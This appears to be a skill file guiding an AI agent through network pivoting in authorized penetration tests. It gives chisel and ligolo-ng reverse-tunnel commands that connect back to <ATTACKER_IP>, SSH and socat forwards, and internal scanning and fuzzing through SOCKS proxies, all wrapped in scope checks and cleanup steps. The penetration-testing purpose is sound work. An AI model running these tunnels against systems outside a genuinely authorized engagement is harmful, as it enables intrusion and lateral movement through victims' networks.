---
name: network-pivot
description: Use when pivoting or tunneling through compromised hosts during an authorized engagement: chisel, ligolo-ng, SSH tunnels, IPv6/dual-homed pivots, SOCKS proxies, internal recon through tunnels, and tunnel cleanup. Pairs with scope-roe and engagement-notes.
---

# Network Pivoting & Tunneling

Authorized internal engagements only. Load `scope-roe` first — confirm internal ranges are in scope, log every tunnel and internal command, and plan cleanup before you start. Do not touch internal hosts outside the allowlist.

## Tooling status on this WSL Kali box

| Tool | Status | Location / install |
|---|---|---|
| chisel | installed | `$HOME/.local/bin/chisel` (also MCP `chisel` tool) |
| ssh / sshd | installed | `/usr/bin/ssh` |
| socat | not installed | `sudo apt install socat` or use chisel |
| proxychains4 | not installed | `sudo apt install proxychains4` (or use `ssh -D` + `curl --socks5-hostname`) |
| sshuttle | not installed | `sudo apt install sshuttle` (needs root on client) |
| ligolo-ng | not installed | `GOBIN=$HOME/.local/bin go install github.com/nicocha30/ligolo-ng/cmd/proxy@latest` and `.../cmd/agent@latest` |
| nmap / curl / httpx / ffuf | installed | system / `tools/bin` |

Remember: `sudo` needs a password on this machine. Prefer tunnels that don't need root (chisel client/server, `ssh -D`, SSH local forwarding). For TUN interfaces (ligolo-ng, sshuttle) root is required.

## Phase 1 — Map the pivot

- Identify the dual-homed / reachable host: `ip addr`, `ip route`, `arp -a`, `cat /etc/hosts`, `/proc/net/tcp`.
- Determine routes to internal networks: `ip route get <internal-ip>`.
- Determine allowed internal ranges from `scope.md`.
- Record pivot host, internal ranges, chosen tool in `attack-graph.md` and `log.md`.

## Phase 2 — Choose the tunnel

### Option A — chisel reverse SOCKS (recommended, no root)

On your WSL Kali (attacker) side:

```bash
# Start chisel server that accepts reverse tunnels; SOCKS listener defaults to 127.0.0.1:1080 when client requests R:socks
chisel server --reverse --port 8080
```

On the pivot host (scope-approved execution):

```bash
# Upload chisel binary for the pivot OS, then:
chisel client <ATTACKER_IP>:8080 R:socks
```

This gives you a SOCKS5 proxy on `127.0.0.1:1080` on your attacker box.
Use explicit port-forward form instead of SOCKS when you only need one port:

```bash
chisel client <ATTACKER_IP>:8080 R:8443:10.10.10.20:443
```

### Option B — SSH dynamic SOCKS (if you have SSH access)

```bash
ssh -N -D 127.0.0.1:1080 user@pivot-host
# or single port forward:
ssh -N -L 127.0.0.1:8443:10.10.10.20:443 user@pivot-host
```

### Option C — ligolo-ng (TUN-based, needs root on attacker)

```bash
# attacker (needs root):
sudo $HOME/.local/bin/proxy -selfcert -laddr 0.0.0.0:11601
# pivot host:
agent -connect <ATTACKER_IP>:11601 -ignore-cert
# then in ligolo prompt: session -> iface_create -> start, route internal subnet
```

### Option D — socat single port forward (if installed on pivot)

```bash
socat TCP-LISTEN:8443,fork,reuseaddr TCP:10.10.10.20:443
```

## Phase 3 — Internal recon through the tunnel

With SOCKS5 at `127.0.0.1:1080`:

```bash
# Port scan through proxy (TCP connect scan required; raw SYN won't work through SOCKS)
proxychains4 nmap -sT -Pn -n -p 80,443,445,3389,5985,8080 <internal-target>
# or if proxychains isn't installed, use a port-specific chisel forward for nmap, or:
nmap -sT -Pn -n -p 445 <internal-target>        # only if routing exists

# HTTP probing through SOCKS
curl -s --socks5-hostname 127.0.0.1:1080 http://internal-host/
httpx -u http://internal-host -http-proxy socks5://127.0.0.1:1080 -silent -title -tech-detect
ffuf -u http://internal-host/FUZZ -w $HOME/.local/share/seclists/Discovery/Web-Content/common.txt -x socks5://127.0.0.1:1080

# Through a chisel port forward (no SOCKS needed)
curl -s http://127.0.0.1:8443/
nmap -sT -Pn -p 8443 127.0.0.1
```

Notes:
- DNS through SOCKS: `curl --socks5-hostname` resolves via proxy; other tools may need `proxychains4` (with `proxy_dns`) or explicit `--resolve`/`-H Host`.
- Use `nmap -sT` (connect scan) via proxy; `-sS` requires raw sockets and bypasses proxy.
- Keep concurrency/rate low inside client networks; avoid `-T4`/`-T5` until you know the environment.

## Phase 4 — Second-hop pivots

- From pivot A, upload chisel/agent again on newly reached host B and reverse-tunnel to attacker or chain through A.
- Keep a table in `attack-graph.md`: Pivot host | Internal range | Tunnel type | Attacker listener | Status.
- Clean up old listeners before creating new ones; don't leave multiple orphaned tunnels.

## Phase 5 — Cleanup & evidence

- Kill chisel server/client/agent processes on both sides; remove uploaded binaries if RoE requires (record paths + hashes in log).
- Log tunnel commands, internal scans, and evidence paths in `log.md`, `state.md`, `attack-graph.md`.
- Findings discovered via pivot get `candidate` entries in `findings.md`.

## Safety / stop conditions

- Internal host/range not in `scope.md` → do not scan; log out-of-scope and stop.
- Tunnel degrades client network or looks suspicious to blue team → pause per RoE contact.
- No credential dumping / persistence on pivot hosts unless explicitly authorized.
